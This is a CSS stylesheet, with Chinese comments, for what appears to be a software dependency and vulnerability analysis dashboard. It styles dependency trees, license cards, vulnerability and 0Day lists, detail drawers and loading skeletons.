/* ============================================================
   INFO CARD — 修复卡片高度不一致、内边距不匀
   ============================================================ */
.info-card-fill {
  background: #fff;
  border: 1px solid #edf0f3;
  border-radius: 8px;
  padding: 16px 16px;
  display: flex;
  flex-direction: column;
  box-shadow: 0 1px 2px rgba(0,0,0,0.03);
  transition: box-shadow 0.15s, border-color 0.15s;
}
.info-card-fill:hover {
  box-shadow: 0 2px 8px rgba(0,0,0,0.05);
  border-color: #e0e3e8;
}
/* 同一行卡片等高：内容不足时底部留白，但保持边框对齐 */
.info-card-fill { min-height: 0; }
.info-card-fill--wide { grid-column: 1 / -1; }
/* 依赖关系树独占左列：跨所有行，右侧三张卡片竖排 */
.info-card-fill--tree {
  grid-column: 1;
  grid-row: 1 / -1;
  min-width: 0;
}
/* 表格区域自适应填满卡片剩余高度，内容超长才滚动 */
.info-card-fill--tree .dep-tree-table {
  flex: 1;
  min-height: 0;
  overflow: auto;
  padding-right: 4px;
}
.info-card-fill--tree .dep-tree-table::-webkit-scrollbar { width: 6px; height: 6px; }
.info-card-fill--tree .dep-tree-table::-webkit-scrollbar-thumb { background: #e5e7eb; border-radius: 999px; }
.info-card-fill--tree .dep-tree-table::-webkit-scrollbar-thumb:hover { background: #d1d5db; }

.card-header {
  display: flex;
  align-items: center;
  gap: 8px;
  margin-bottom: 12px;
}
.card-header-ico {
  font-size: 16px;
  line-height: 1;
  color: #3861ce;
  opacity: 0.8;
  flex-shrink: 0;
}
.card-title {
  font-size: 14px;
  font-weight: 700;
  color: #111827;
  display: flex;
  align-items: center;
  gap: 8px;
  flex: 1;
  min-width: 0;
}
.card-badge {
  font-size: 11px;
  font-weight: 600;
  color: #6b7280;
  background: #f3f4f6;
  padding: 2px 8px;
  border-radius: 4px;
  white-space: nowrap;
  flex-shrink: 0;
}
.card-badge--sk { background: #e5e7eb; color: #9ca3af; }

/* ============================================================
   INFO DL — 修复 dt/dd 在窄屏不对齐
   ============================================================ */
.info-dl { margin: 0; }
.info-row {
  display: grid;
  grid-template-columns: minmax(64px, 80px) 1fr;
  gap: 10px;
  padding: 8px 0;
  border-bottom: 1px solid #f3f4f6;
  font-size: 13px;
  align-items: baseline;
}
.info-row:last-child { border-bottom: none; }
.info-row dt { color: #9ca3af; font-weight: 500; word-break: keep-all; }
.info-row dd { margin: 0; color: #374151; word-break: break-word; min-width: 0; }

.badge {
  display: inline-block;
  padding: 2px 8px;
  background: #f3f4f6;
  border-radius: 4px;
  font-size: 11px;
  color: #374151;
}
.badge-lic { background: rgba(56,97,206,0.08); color: #3861ce; font-weight: 500; }
.na-text { color: #d1d5db; }
.link-text { color: #3861ce; text-decoration: none; font-weight: 500; }
.link-text:hover { text-decoration: underline; }
.desc-text {
  margin: 0;
  font-size: 13px;
  color: #6b7280;
  line-height: 1.7;
}

/* ============================================================
   MONO TEXT（许可证编码 / 组件坐标）
   ============================================================ */
.mono-text {
  font-family: 'SF Mono', 'Cascadia Code', Consolas, monospace;
  font-size: 12px;
  word-break: break-all;
}

/* ============================================================
   空数据占位提示
   ============================================================ */
.empty-note {
  padding: 14px 0;
  text-align: center;
  font-size: 12px;
  color: #d1d5db;
  letter-spacing: 0.02em;
}

/* ============================================================
   许可证概览（与下方卡片组留出间距）
   ============================================================ */
.lic-summary { margin-bottom: 16px; }

/* ============================================================
   TAG CLOUD
   ============================================================ */
.tag-cloud { display: flex; flex-wrap: wrap; gap: 6px; }
.tag-pill {
  display: inline-block;
  padding: 3px 10px;
  font-size: 11px;
  font-weight: 500;
  color: #374151;
  background: #f3f4f6;
  border-radius: 999px;
  border: 1px solid #e5e7eb;
}
.tag-cloud--sk { gap: 8px; }
.sk-pill {
  display: inline-block;
  height: 24px;
  width: 56px;
  border-radius: 999px;
  background: linear-gradient(90deg, #e5e7eb 25%, #f0f1f3 50%, #e5e7eb 75%);
  background-size: 200% 100%;
  animation: shimmer 1.8s ease-in-out infinite;
}

/* ============================================================
   SKELETON
   ============================================================ */
@keyframes shimmer {
  0% { background-position: 200% 0; }
  100% { background-position: -200% 0; }
}
.sk-block {
  display: inline-block;
  height: 14px;
  border-radius: 6px;
  background: linear-gradient(90deg, #e5e7eb 25%, #f3f4f6 50%, #e5e7eb 75%);
  background-size: 200% 100%;
  animation: shimmer 1.8s ease-in-out infinite;
}
.sk-line {
  height: 12px;
  border-radius: 4px;
  margin-bottom: 10px;
  background: linear-gradient(90deg, #e5e7eb 25%, #f3f4f6 50%, #e5e7eb 75%);
  background-size: 200% 100%;
  animation: shimmer 1.8s ease-in-out infinite;
}
.sk-line:nth-child(1) { width: 85%; }
.sk-line:nth-child(2) { width: 68%; }
.sk-line:nth-child(3) { width: 76%; }

.dep-skeleton-note {
  margin-top: 12px;
  text-align: center;
  font-size: 12px;
  color: #d1d5db;
  letter-spacing: 0.02em;
}
.sk-dep-row {
  display: flex;
  align-items: center;
  gap: 10px;
  padding: 10px 0;
  border-bottom: 1px solid #f3f4f6;
}
.sk-dep-row:last-child { border-bottom: none; }
.sk-block--name { flex: 1; height: 15px; }
.sk-block--ver { width: 70px; height: 13px; }
.sk-block--lic { width: 70px; height: 13px; border-radius: 4px; }

.sk-vuln-row {
  display: flex;
  align-items: center;
  gap: 10px;
  padding: 10px 0;
  border-bottom: 1px solid #f3f4f6;
}
.sk-vuln-row:last-child { border-bottom: none; }
.sk-block--lvl { width: 42px; height: 22px; border-radius: 4px; }
.sk-block--id { width: 110px; height: 13px; }
.sk-block--desc { flex: 1; height: 13px; }
.sk-block--st { width: 50px; height: 13px; }

.sk-block--title { flex: 1; height: 16px; max-width: 160px; }
.sk-block--badge { width: 44px; height: 18px; border-radius: 4px; }
.sk-info-row {
  display: grid;
  grid-template-columns: minmax(64px, 80px) 1fr;
  gap: 8px;
  padding: 8px 0;
  border-bottom: 1px solid #f0f1f3;
}
.sk-info-row:last-child { border-bottom: none; }
.sk-block--dt { height: 12px; width: 50px; }
.sk-block--dd { height: 12px; width: 70px; }

.sk-contrib-row {
  display: flex;
  align-items: center;
  gap: 10px;
  padding: 10px 0;
  border-bottom: 1px solid #f3f4f6;
}
.sk-contrib-row:last-child { border-bottom: none; }
.sk-block--rank { width: 22px; height: 18px; border-radius: 50%; }
.sk-avatar {
  width: 32px;
  height: 32px;
  border-radius: 50%;
  background: linear-gradient(135deg, #e5e7eb 25%, #f3f4f6 50%, #e5e7eb 75%);
  background-size: 200% 100%;
  animation: shimmer 1.8s ease-in-out infinite;
  flex-shrink: 0;
}
.sk-block--cname { width: 100px; height: 13px; }
.sk-block--cbar { flex: 1; height: 8px; border-radius: 4px; }
.sk-block--ccnt { width: 70px; height: 13px; }

.sk-version-row {
  display: flex;
  align-items: center;
  gap: 12px;
  padding: 13px 14px;
  margin-bottom: 8px;
  background: #fafafa;
  border: 1px solid #eceef2;
  border-radius: 6px;
}
.sk-version-left { display: flex; align-items: center; gap: 8px; }
.sk-version-mid { display: flex; flex: 1; gap: 16px; }
.sk-version-right { flex-shrink: 0; }
.sk-block--pill { width: 36px; height: 18px; border-radius: 4px; }
.sk-block--vnum { width: 52px; height: 16px; }
.sk-block--vdate { width: 90px; height: 12px; }
.sk-block--vvuln { width: 70px; height: 12px; }
.sk-block--vscore { width: 64px; height: 14px; border-radius: 4px; }

/* ============================================================
   STAT CARDS — 修复窄屏下网格崩坏
   ============================================================ */
.stat-grid-2 { display: grid; grid-template-columns: 1fr 1fr; gap: 10px; }
.stat-grid-3 { display: grid; grid-template-columns: 1fr 1fr 1fr; gap: 10px; }
.stat-grid-4 { display: grid; grid-template-columns: 1fr 1fr 1fr 1fr; gap: 10px; }
.stat-grid-5 { display: grid; grid-template-columns: repeat(5, 1fr); gap: 10px; }

.stat-card {
  background: #f9fafb;
  border-radius: 6px;
  padding: 14px 10px;
  text-align: center;
  border: 1px solid transparent;
  transition: all .15s;
  position: relative;
  overflow: hidden;
}
.stat-card:hover { border-color: #e5e7eb; background: #fff; }
.stat-card--accent { background: linear-gradient(145deg, #f8f9fb, #f3f4f6); }
.stat-card--risk { border-left: 3px solid #ef4444; }
.stat-card--crit { border-left: 3px solid #dc2626; }
.stat-card--high { border-left: 3px solid #d97706; }
.stat-card--med { border-left: 3px solid #2563eb; }
.stat-card--low { border-left: 3px solid #6b7280; }

/* 许可证概览 stat-card：图标居左 + 大图标 */
.lic-stat-card {
  display: flex;
  align-items: center;
  gap: 12px;
  text-align: left;
  padding: 14px 12px;
}
.lic-stat-card .stat-ico {
  display: inline-flex;
  align-items: center;
  justify-content: center;
  width: 44px;
  height: 44px;
  border-radius: 8px;
  color: #fff;
  flex-shrink: 0;
}
.lic-stat-card .stat-ico svg {
  width: 22px;
  height: 22px;
}
.lic-stat-card .stat-ico--total { background: linear-gradient(135deg, #4f46e5, #7c3aed); }
.lic-stat-card .stat-ico--ok { background: linear-gradient(135deg, #16a34a, #22c55e); }
.lic-stat-card .stat-ico--warn { background: linear-gradient(135deg, #d97706, #f59e0b); }
.lic-stat-card .stat-ico--type { background: linear-gradient(135deg, #2563eb, #3b82f6); }
/* 集成风险 KPI 格：图标与数值按风险等级着色 */
.lic-stat-card .stat-ico--low { background: linear-gradient(135deg, #16a34a, #22c55e); }
.lic-stat-card .stat-ico--mid { background: linear-gradient(135deg, #d97706, #f59e0b); }
.lic-stat-card .stat-ico--high { background: linear-gradient(135deg, #dc2626, #ef4444); }
.lic-risk-val--low { color: #16a34a; }
.lic-risk-val--mid { color: #d97706; }
.lic-risk-val--high { color: #dc2626; }
.lic-stat-main {
  display: flex;
  flex-direction: column;
  min-width: 0;
}
.lic-stat-card .stat-val {
  font-size: 24px;
  line-height: 1.15;
}
.lic-stat-card .stat-lbl {
  margin-top: 2px;
}

.stat-val {
  display: block;
  font-size: 26px;
  font-weight: 800;
  color: #111827;
  font-variant-numeric: tabular-nums;
  line-height: 1.2;
}
.stat-lbl {
  display: block;
  font-size: 11px;
  color: #9ca3af;
  margin-top: 4px;
}

/* ============================================================
   FANCY STAT CARD — 依赖统计卡（浅色主题，与其他卡片一致）
   ============================================================ */
.info-card-fill--fancy {
  background: linear-gradient(145deg, #f8f9fb, #f3f4f6);
  border: 1px solid #edf0f3;
  color: #111827;
  position: relative;
  overflow: hidden;
}
.info-card-fill--fancy::before {
  content: '';
  position: absolute;
  width: 220px;
  height: 220px;
  border-radius: 50%;
  background: radial-gradient(circle, rgba(56,97,206,0.05), transparent 70%);
  top: -70px;
  right: -60px;
  pointer-events: none;
}
.info-card-fill--fancy .card-title { color: #111827; }
.info-card-fill--fancy .card-header-ico { color: #3861ce; opacity: 1; }
.card-badge--fancy {
  background: #fff;
  color: #3861ce;
  border: 1px solid rgba(56,97,206,0.2);
}
.fancy-stats {
  display: grid;
  grid-template-columns: 1fr 1fr;
  gap: 8px;
  position: relative;
}
.fancy-stat {
  background: #fff;
  border: 1px solid #e5e7eb;
  border-radius: 6px;
  padding: 9px 8px;
  text-align: center;
  transition: transform 0.15s, background 0.15s, border-color 0.15s;
}
.fancy-stat:hover { transform: translateY(-2px); background: #fff; border-color: #d1d5db; }
.fancy-val {
  display: block;
  font-size: 20px;
  font-weight: 800;
  line-height: 1.2;
  font-variant-numeric: tabular-nums;
}
.fancy-lbl {
  display: block;
  font-size: 11px;
  color: #9ca3af;
  margin-top: 3px;
}
.fancy-stat--total .fancy-val { color: #d97706; }
.fancy-stat--groups .fancy-val { color: #2563eb; }
.fancy-stat--artifacts .fancy-val { color: #059669; }
.fancy-stat--direct .fancy-val { color: #0891b2; }
.fancy-stat--transitive .fancy-val { color: #7c3aed; }
.fancy-stat--unknown .fancy-val { color: #ef4444; }
.fancy-rate { margin-top: 12px; position: relative; }
.fancy-rate-track {
  height: 6px;
  background: #e5e7eb;
  border-radius: 999px;
  overflow: hidden;
}
.fancy-rate-fill {
  height: 100%;
  background: linear-gradient(90deg, #34d399, #0891b2);
  border-radius: 999px;
  transition: width 0.3s;
}
.fancy-rate-text {
  display: block;
  font-size: 11px;
  color: #6b7280;
  margin-top: 6px;
  text-align: right;
}

/* ============================================================
   DEPENDENCY TREE — 依赖关系树（带表头的表格结构）
   ============================================================ */
/* 表格容器：自适应卡片宽度，内容超宽时在容器内横向滚动 */
.dep-tree-table {
  font-size: 12.5px;
  min-width: 0;
}
/* 表头行 */
.dep-th-row,
.dep-tr {
  display: grid;
  grid-template-columns:
    minmax(190px, 1.6fr)
    minmax(130px, 1.2fr)
    minmax(110px, 1fr)
    minmax(70px, 0.7fr)
    minmax(70px, 0.7fr)
    minmax(100px, 1fr)
    72px;
  gap: 10px;
  align-items: center;
  padding: 8px 12px;
  min-width: 860px;
}
.dep-th-row {
  position: sticky;
  top: 0;
  z-index: 1;
  background: #f8f9fa;
  border-bottom: 1px solid #e5e7eb;
  border-radius: 6px 8px 0 0;
  font-size: 11px;
  font-weight: 700;
  color: #6b7280;
  white-space: nowrap;
}
.dep-th--op { text-align: center; }
/* 数据行 */
.dep-tr {
  border-bottom: 1px solid #f3f4f6;
  transition: background .15s;
}
.dep-tr:last-child { border-bottom: none; }
.dep-td {
  min-width: 0;
  overflow: hidden;
  text-overflow: ellipsis;
  white-space: nowrap;
}
.dep-td--name {
  display: flex;
  align-items: center;
  gap: 6px;
  font-weight: 500;
  color: #111827;
}
.dep-td--mono {
  font-family: 'SF Mono', 'Cascadia Code', Consolas, monospace;
  font-size: 11.5px;
  color: #6b7280;
}
.dep-td--mono.is-unknown { color: #b45309; font-style: italic; }
.dep-td--ver { font-variant-numeric: tabular-nums; color: #374151; }
.dep-td--op { text-align: center; }
/* 根节点行 */
.dep-tr--root {
  background: linear-gradient(145deg, #fafafa, #f6f7f8);
  font-weight: 700;
  color: #111827;
}
.dep-root-ver {
  font-weight: 600;
  color: #3861ce;
  font-variant-numeric: tabular-nums;
}
/* 分组行 */
.dep-tr--group {
  cursor: pointer;
  user-select: none;
  background: #fafafa;
  font-weight: 700;
  color: #4b5563;
  font-family: 'SF Mono', 'Cascadia Code', Consolas, monospace;
  font-size: 11.5px;
}
.dep-tr--group:hover { background: #f3f4f6; }
.dep-group-count {
  font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', 'PingFang SC', sans-serif;
  font-size: 11px;
  font-weight: 600;
  color: #9ca3af;
  background: #f3f4f6;
  border-radius: 999px;
  padding: 1px 8px;
  white-space: nowrap;
}
/* 叶子行 */
.dep-tr--leaf { cursor: pointer; }
.dep-tr--leaf:hover { background: #f9fafb; }
.dep-tr--leaf.is-selected { background: rgba(56, 97, 206, 0.08); }
.dep-tr--leaf.is-selected .dep-td--name { color: #3861ce; font-weight: 600; }
.dep-leaf-name { padding-left: 14px; }
.dep-indent { flex-shrink: 0; }
/* 展开箭头 / 圆点（表格内沿用） */
.tree-caret {
  width: 12px;
  flex-shrink: 0;
  font-size: 10px;
  color: #9ca3af;
  text-align: center;
  transition: transform .15s;
}
.tree-caret.is-open { transform: rotate(90deg); color: #3861ce; }
.tree-dot {
  width: 8px;
  height: 8px;
  border-radius: 50%;
  background: #2563eb;
  flex-shrink: 0;
}
.tree-dot--root {
  width: 10px;
  height: 10px;
  background: #3861ce;
  box-shadow: 0 0 0 3px rgba(56, 97, 206, 0.12);
}
/* 下载按钮 */
.dep-download-btn {
  display: inline-block;
  padding: 3px 12px;
  font-size: 11.5px;
  font-weight: 600;
  color: #fff;
  background: #3861ce;
  border-radius: 6px;
  text-decoration: none;
  white-space: nowrap;
  transition: filter 0.15s;
}
.dep-download-btn:hover { filter: brightness(0.92); }

/* ============================================================
   DEPENDENCY CHARTS — 依赖饼图
   ============================================================ */
.pie-chart {
  width: 100%;
  height: 180px;
  margin-top: 4px;
}

/* ============================================================
   VULN TIP — 漏洞状态提示条
   ============================================================ */
.vuln-tip {
  display: flex;
  align-items: flex-start;
  gap: 12px;
  margin-bottom: 16px;
  padding: 14px 16px;
  background: linear-gradient(135deg, rgba(56, 97, 206, 0.08), rgba(56, 97, 206, 0.02));
  border: 1px solid rgba(56, 97, 206, 0.18);
  border-left: 4px solid #3861ce;
  border-radius: 8px;
}
.vuln-tip.is-clean {
  background: linear-gradient(135deg, rgba(22, 163, 74, 0.08), rgba(22, 163, 74, 0.02));
  border-color: rgba(22, 163, 74, 0.18);
  border-left-color: #16a34a;
}
.vuln-tip-ico {
  font-size: 20px;
  line-height: 1.3;
  flex-shrink: 0;
}
.vuln-tip-body {
  min-width: 0;
}
.vuln-tip-title {
  margin: 0 0 4px;
  font-size: 14px;
  font-weight: 700;
  color: #111827;
}
.vuln-tip.is-clean .vuln-tip-title { color: #166534; }
.vuln-tip-text {
  margin: 0;
  font-size: 12.5px;
  color: #6b7280;
  line-height: 1.65;
}

/* ============================================================
   VULNERABILITY — 修复列表换行错位
   ============================================================ */
.vuln-trend-bar {
  display: flex;
  height: 6px;
  border-radius: 3px;
  overflow: hidden;
  margin-top: 14px;
  background: #f3f4f6;
}
.vuln-trend-seg { transition: width 0.5s ease; }
.vuln-trend-seg.crit { background: #dc2626; }
.vuln-trend-seg.high { background: #d97706; }
.vuln-trend-seg.med { background: #2563eb; }
.vuln-trend-seg.low { background: #9ca3af; }

.vuln-list-item {
  display: flex;
  flex-wrap: wrap;
  align-items: center;
  gap: 8px;
  padding: 9px 0;
  border-bottom: 1px solid #f3f4f6;
  font-size: 13px;
  cursor: pointer;
  border-radius: 6px;
  transition: background 0.15s;
}
.vuln-list-item:hover { background: #f9fafb; }
.vuln-list-item:last-child { border-bottom: none; }
/* 漏洞骨架列表：与真实列表间距一致 */
.vuln-sk-list { margin-top: 2px; }
.vuln-level {
  display: inline-block;
  padding: 2px 8px;
  border-radius: 4px;
  font-size: 11px;
  font-weight: 600;
  flex-shrink: 0;
}
.level--high { background: #fef2f2; color: #dc2626; }
.level--med { background: #eff6ff; color: #2563eb; }
.level--crit { background: #fef2f2; color: #991b1b; }
.level--low { background: #f9fafb; color: #6b7280; }
.vuln-id {
  font-family: 'SF Mono', 'Cascadia Code', monospace;
  font-size: 12px;
  color: #374151;
  min-width: 110px;
  flex-shrink: 0;
}
.vuln-desc { flex: 1; color: #6b7280; min-width: 0; }
.vuln-cvss {
  display: inline-block;
  margin-left: 8px;
  font-size: 11px;
  font-weight: 600;
  font-variant-numeric: tabular-nums;
  color: #374151;
  background: #f3f4f6;
  border-radius: 999px;
  padding: 1px 8px;
  white-space: nowrap;
}
.vuln-more {
  color: #d1d5db;
  font-size: 15px;
  line-height: 1;
  flex-shrink: 0;
  transition: color 0.15s, transform 0.15s;
}
.vuln-list-item:hover .vuln-more { color: #3861ce; transform: translateX(2px); }

/* 0Day 标签：与等级徽标并列，用深色描边区别于普通等级色 */
.vuln-zd-tag {
  display: inline-block;
  flex-shrink: 0;
  padding: 2px 7px;
  border: 1px solid rgba(56, 97, 206, 0.45);
  border-radius: 4px;
  background: #fff;
  color: #3861ce;
  font-size: 11px;
  font-weight: 700;
  letter-spacing: 0.02em;
  line-height: 1.5;
}
.vuln-zd-tag--lg { font-size: 12px; padding: 3px 9px; vertical-align: 2px; }
.vd-zd-title { margin-left: 8px; }

/* ============================================================
   0Day 漏洞卡片列表
   与供应链的行式列表刻意区分：0Day 没有编号与 CVSS，用卡片承载
   「类别 + 涉及组件 + 涉及文件」，并在顶部固定 0Day 标签与等级。
   ============================================================ */
.zd-section { margin-bottom: 4px; }
.zd-section-hd {
  display: flex;
  align-items: baseline;
  justify-content: space-between;
  gap: 12px;
  margin: 0 2px 10px;
}
.zd-section-title { font-size: 13.5px; font-weight: 600; color: #111827; }
.zd-section-hint { font-size: 12px; color: #9ca3af; }

.zd-card-grid {
  display: grid;
  grid-template-columns: 1fr 1fr;
  gap: 12px;
}
@media (max-width: 1000px) {
  .zd-card-grid { grid-template-columns: 1fr; }
}

.zd-card {
  display: flex;
  flex-direction: column;
  gap: 8px;
  width: 100%;
  padding: 14px 16px 13px;
  border: 1px solid #edf0f3;
  border-left: 3px solid rgba(56, 97, 206, 0.55);
  border-radius: 6px;
  background: #fff;
  cursor: pointer;
  text-align: left;
  font: inherit;
  transition: border-color 0.15s, box-shadow 0.15s, transform 0.15s;
}
.zd-card:hover {
  border-color: rgba(56, 97, 206, 0.35);
  border-left-color: #3861ce;
  box-shadow: 0 2px 10px rgba(56, 97, 206, 0.08);
}
.zd-card:focus-visible {
  outline: 2px solid rgba(56, 97, 206, 0.4);
  outline-offset: 2px;
}
.zd-card-hd {
  display: flex;
  align-items: center;
  gap: 8px;
}
.zd-card-more {
  margin-left: auto;
  color: #d1d5db;
  font-size: 15px;
  line-height: 1;
  transition: color 0.15s, transform 0.15s;
}
.zd-card:hover .zd-card-more { color: #3861ce; transform: translateX(2px); }

.zd-card-title {
  margin: 0;
  font-size: 13.5px;
  font-weight: 600;
  color: #111827;
  line-height: 1.45;
}

.zd-card-meta {
  margin: 0;
  display: flex;
  flex-direction: column;
  gap: 4px;
}
.zd-card-meta-row {
  display: flex;
  gap: 8px;
  font-size: 12px;
  line-height: 1.5;
  min-width: 0;
}
.zd-card-meta-row dt {
  flex: none;
  width: 56px;
  color: #9ca3af;
}
.zd-card-meta-row dd {
  margin: 0;
  min-width: 0;
  color: #4b5563;
  overflow: hidden;
  text-overflow: ellipsis;
  white-space: nowrap;
}

/* 无 0Day 情报时的空态：说明「没有情报」，不是「确认安全」 */
.vuln-zd-empty {
  margin: 18px 0 8px;
  padding: 22px 0;
  text-align: center;
  color: #9ca3af;
  font-size: 13px;
}

/* 详情抽屉里表示「原文未提供」的占位 */
.vd-muted { color: #9ca3af; }

/* 概览卡内的 0Day 警示行：仅在存在 0Day 时渲染，
   与详情页 0Day 标签同色系，但用浅底整行呈现，便于扫视时捕捉 */
.vuln-zd-notice {
  display: flex;
  align-items: center;
  gap: 8px;
  margin-top: 12px;
  /* 与下方卡片区拉开距离：栅格本身只有内部 gap，没有上外边距 */
  margin-bottom: 16px;
  padding: 9px 12px;
  border: 1px solid rgba(56, 97, 206, 0.22);
  border-radius: 6px;
  background: #fff7f8;
  font-size: 12.5px;
  color: #9f1239;
  line-height: 1.5;
}
.vuln-zd-notice-ico {
  flex-shrink: 0;
  font-size: 13px;
  line-height: 1;
}
.vuln-zd-notice-text b {
  font-weight: 700;
  font-variant-numeric: tabular-nums;
}

/* ============================================================
   VULN ANALYSIS — 漏洞概览 + 等级分布（合并卡）
   ============================================================ */
.vuln-summary {
  /* 概览卡与下方列表栅格之间补间距：栅格自身只有内部 gap，没有上外边距，
     不补这一条两者会贴在一起。 */
  margin-bottom: 16px;
}
.vuln-summary-body {
  display: grid;
  grid-template-columns: minmax(0, 1fr) minmax(0, 1fr);
  gap: 20px;
  align-items: center;
}
.vuln-summary-stats {
  display: flex;
  flex-direction: column;
  gap: 14px;
  min-width: 0;
}
.vuln-summary-stats .stat-grid-2 {
  grid-template-columns: 1fr 1fr;
}
.vuln-summary-chart {
  min-width: 0;
}
@media (max-width: 860px) {
  .vuln-summary-body { grid-template-columns: 1fr; gap: 14px; }
}
.an-chart-box {
  width: 100%;
  height: 220px;
}
@media (max-width: 860px) {
  .an-chart-box { height: 200px; }
}

/* ============================================================
   VULN DETAIL DRAWER — 漏洞详情抽屉
   ============================================================ */
.vd-overlay {
  position: fixed;
  inset: 0;
  background: rgba(15, 23, 42, 0.45);
  z-index: 1000;
  display: flex;
  justify-content: flex-end;
}
.vd-drawer {
  width: 480px;
  max-width: 92vw;
  height: 100%;
  background: #fff;
  display: flex;
  flex-direction: column;
  box-shadow: -8px 0 32px rgba(0, 0, 0, 0.12);
}
.vd-drawer-hd {
  display: flex;
  align-items: flex-start;
  justify-content: space-between;
  gap: 12px;
  padding: 16px 20px;
  border-bottom: 1px solid #e5e7eb;
  flex-shrink: 0;
}
.vd-drawer-title { min-width: 0; }
.vd-cve {
  margin: 0 0 4px;
  font-size: 15px;
  font-weight: 700;
  color: #111827;
  font-family: 'SF Mono', 'Cascadia Code', Consolas, monospace;
}
.vd-name {
  margin: 0;
  font-size: 13px;
  color: #6b7280;
  line-height: 1.5;
  word-break: break-word;
}
.vd-drawer-close {
  flex-shrink: 0;
  width: 28px;
  height: 28px;
  border: none;
  background: #f3f4f6;
  color: #6b7280;
  font-size: 16px;
  line-height: 1;
  border-radius: 6px;
  cursor: pointer;
  transition: background 0.15s, color 0.15s;
}
.vd-drawer-close:hover { background: #fee2e2; color: #3861ce; }
.vd-drawer-body {
  flex: 1;
  overflow-y: auto;
  padding: 16px 20px 28px;
}
.vd-dl { margin: 0; }
.vd-dl-row {
  display: grid;
  grid-template-columns: 92px 1fr;
  gap: 10px;
  padding: 7px 0;
  border-bottom: 1px solid #f3f4f6;
  font-size: 13px;
  align-items: baseline;
}
.vd-dl-row:last-child { border-bottom: none; }
.vd-dl-row dt { color: #9ca3af; font-weight: 500; word-break: keep-all; }
.vd-dl-row dd { margin: 0; color: #374151; word-break: break-word; min-width: 0; }
.vd-cvss { font-variant-numeric: tabular-nums; font-weight: 700; color: #111827; }
.vd-section { margin-top: 18px; }
.vd-section h4 {
  margin: 0 0 8px;
  font-size: 13px;
  font-weight: 700;
  color: #111827;
}
.vd-section p {
  margin: 0;
  font-size: 13px;
  color: #6b7280;
  line-height: 1.7;
  word-break: break-word;
}
.vd-refs {
  margin: 0;
  padding: 0;
  list-style: none;
  display: flex;
  flex-direction: column;
  gap: 6px;
}
.vd-refs a {
  display: block;
  font-size: 12px;
  color: #2563eb;
  text-decoration: none;
  word-break: break-all;
  line-height: 1.5;
}
.vd-refs a:hover { text-decoration: underline; }
.vd-source {
  font-size: 12px;
  color: #2563eb;
  text-decoration: none;
  word-break: break-all;
  line-height: 1.5;
}
.vd-source:hover { text-decoration: underline; }

/* ============================================================
   LICENSE — 许可证卡片 + 详情抽屉
   ============================================================ */
/* 许可证分析：属性结构 + 合规评估 */
.lic-analysis {
  margin-bottom: 16px;
}
.lic-analysis-body {
  display: grid;
  grid-template-columns: minmax(0, 1.2fr) minmax(0, 1fr);
  gap: 24px;
  align-items: center;
}
/* 允许/受限/必要 彩色 icon（数量展示） */
.lic-count-ico {
  display: inline-flex;
  align-items: center;
  justify-content: center;
  width: 32px;
  height: 32px;
  border-radius: 6px;
  font-size: 14px;
  font-weight: 800;
  color: #fff;
  flex-shrink: 0;
  box-shadow: 0 1px 3px rgba(0, 0, 0, 0.12);
}
.lic-count-ico--perm { background: linear-gradient(135deg, #16a34a, #22c55e); }
.lic-count-ico--lim { background: linear-gradient(135deg, #dc2626, #ef4444); }
.lic-count-ico--cond { background: linear-gradient(135deg, #2563eb, #3b82f6); }
/* 属性占比环形图容器 */
.lic-attr-chart {
  width: 100%;
  height: 180px;
  min-width: 0;
}
/* 允许/受限/必要 数量展示 */
.lic-attr-counts {
  display: flex;
  flex-direction: column;
  gap: 10px;
  min-width: 0;
}
.lic-attr-count {
  display: flex;
  align-items: center;
  gap: 8px;
  padding: 12px 14px;
  background: #f9fafb;
  border: 1px solid #eceef2;
  border-radius: 6px;
  font-size: 13px;
}
.lic-attr-count-name {
  color: #6b7280;
  font-weight: 500;
}
.lic-attr-count-num {
  margin-left: auto;
  font-weight: 700;
  color: #111827;
  font-variant-numeric: tabular-nums;
}
.lic-attr-count-pct {
  width: 44px;
  text-align: right;
  font-size: 11px;
  font-weight: 600;
  color: #9ca3af;
  font-variant-numeric: tabular-nums;
}
@media (max-width: 860px) {
  .lic-analysis-body { grid-template-columns: 1fr; gap: 16px; }
}
/* 许可证卡片：可点击，hover 上浮 */
.lic-card {
  min-width: 0;
  cursor: pointer;
  transition: box-shadow 0.15s, border-color 0.15s, transform 0.15s;
}
.lic-card:hover {
  box-shadow: 0 4px 14px rgba(0, 0, 0, 0.07);
  border-color: #d7dbe2;
  transform: translateY(-2px);
}
.lic-card .card-title { color: #111827; }
.lic-card--sk .card-title { min-width: 0; }
.lic-card--sk .sk-block--title { max-width: none; }

/* 多许可证：一行一个，紧凑卡片（标题 + 徽章同行，下方统计格） */
.lic-card .card-header .lic-meta {
  margin-bottom: 0;
  margin-left: auto;
}
.lic-card .card-title {
  overflow: hidden;
  text-overflow: ellipsis;
  white-space: nowrap;
}

/* 卡片顶部：类型 + 批准状态徽章 */
.lic-meta {
  display: flex;
  align-items: center;
  gap: 8px;
  margin-bottom: 12px;
}
.lic-type-badge {
  background: rgba(56, 97, 206, 0.08);
  color: #3861ce;
  font-weight: 600;
}
/* 许可证版本徽章 */
.lic-ver-badge {
  background: #eff6ff;
  color: #2563eb;
  font-weight: 600;
  font-variant-numeric: tabular-nums;
}
.lic-st {
  font-size: 11px;
  font-weight: 600;
}
.lic-st--ok { background: #dcfce7; color: #16a34a; }
.lic-st--warn { background: #fef3c7; color: #d97706; }

/* 卡片中部：允许 / 受限 / 必要 统计格 */
.lic-props {
  display: grid;
  grid-template-columns: repeat(3, 1fr);
  gap: 8px;
  margin-bottom: 14px;
}
.lic-prop {
  display: flex;
  flex-direction: column;
  align-items: center;
  justify-content: center;
  gap: 3px;
  padding: 8px 4px;
  border-radius: 6px;
  font-size: 11px;
  font-weight: 600;
  text-align: center;
  line-height: 1.3;
}
.lic-prop--perm { background: #f0fdf4; color: #16a34a; }
.lic-prop--lim { background: #fef2f2; color: #dc2626; }
.lic-prop--cond { background: #eff6ff; color: #2563eb; }

/* ===== 许可证详情抽屉 ===== */
.ld-overlay {
  position: fixed;
  inset: 0;
  background: rgba(15, 23, 42, 0.45);
  z-index: 1000;
  display: flex;
  justify-content: flex-end;
}
.ld-drawer {
  width: 480px;
  max-width: 92vw;
  height: 100%;
  background: #fff;
  display: flex;
  flex-direction: column;
  box-shadow: -8px 0 32px rgba(0, 0, 0, 0.12);
}
.ld-drawer-hd {
  display: flex;
  align-items: flex-start;
  justify-content: space-between;
  gap: 12px;
  padding: 16px 20px;
  border-bottom: 1px solid #e5e7eb;
  flex-shrink: 0;
}
